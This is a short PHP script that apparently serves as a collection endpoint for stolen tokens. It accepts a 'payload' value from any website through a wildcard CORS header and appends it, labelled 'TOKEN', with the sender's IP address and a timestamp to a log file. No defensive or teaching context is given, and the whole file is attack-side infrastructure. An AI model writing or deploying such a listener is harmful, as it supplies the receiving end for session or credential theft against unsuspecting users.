<?php
    header("Access-Control-Allow-Origin: *");

    if(isset($_GET['payload'])){
        $payload = $_GET['payload'];
        $time = date('Y-m-d H:i:s');
        $ip = $_SERVER['REMOTE_ADDR'];

        $log = "[$time] IP: $ip | TOKEN: $payload \n";
        file_put_contents('logs.txt',$log,FILE_APPEND);
        http_response_code(200);
    }
?>